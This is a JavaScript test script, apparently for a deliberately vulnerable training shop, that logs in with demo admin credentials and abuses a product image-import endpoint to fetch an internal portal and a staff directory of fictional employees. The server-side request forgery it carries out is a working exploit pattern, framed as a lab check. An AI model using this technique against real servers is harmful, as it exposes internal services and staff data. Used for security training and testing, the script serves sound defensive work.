import assert from 'node:assert/strict';

const base=process.env.TECH_STORE_BASE??'http://127.0.0.1:8090';
const login=await fetch(base+'/api/v1/auth/login',{
 method:'POST',
 headers:{'Content-Type':'application/json'},
 body:JSON.stringify({email:'admin@tech-store.com',password:'AdminDemo!2026'})
});
assert.equal(login.status,200,'Shop Admin login');
const {access_token:token}=await login.json();
assert.ok(token,'Shop Admin token');

async function importUrl(url){
 const response=await fetch(base+'/api/v1/products/1000/image/import',{
  method:'POST',
  headers:{'Content-Type':'application/json',Authorization:'Bearer '+token},
  body:JSON.stringify({url})
 });
 assert.equal(response.status,200,url+' should return HTTP 200');
 const body=await response.json();
 assert.equal(body.upstream_status,200);
 assert.equal(body.image_saved,false);
 return body.preview;
}

const homepage=await importUrl('http://127.0.0.1:8092/');
assert.match(homepage,/Super Insecure Tech Store Internal Portal/);
assert.match(homepage,/href="\/staff"/);

const preview=await importUrl('http://127.0.0.1:8092/staff');
const directory=JSON.parse(preview);
assert.equal(directory.organization,'Super Insecure Tech Store');
assert.equal(directory.department,'Internal Operations');
assert.equal(directory.employees.length,4);
assert.deepEqual(directory.employees.map(e=>e.name),[
 'Emily Carter','James Mitchell','Olivia Bennett','Ethan Brooks'
]);
assert.deepEqual(directory.employees.map(e=>e.email),[
 'emily.carter@tech-store.com','james.mitchell@tech-store.com',
 'olivia.bennett@tech-store.com','ethan.brooks@tech-store.com'
]);
assert.ok(directory.employees.every(e=>e.id&&e.department));
console.log('API07 SSRF: internal HTML portal reached; staff directory with four fictional employees returned as JSON');
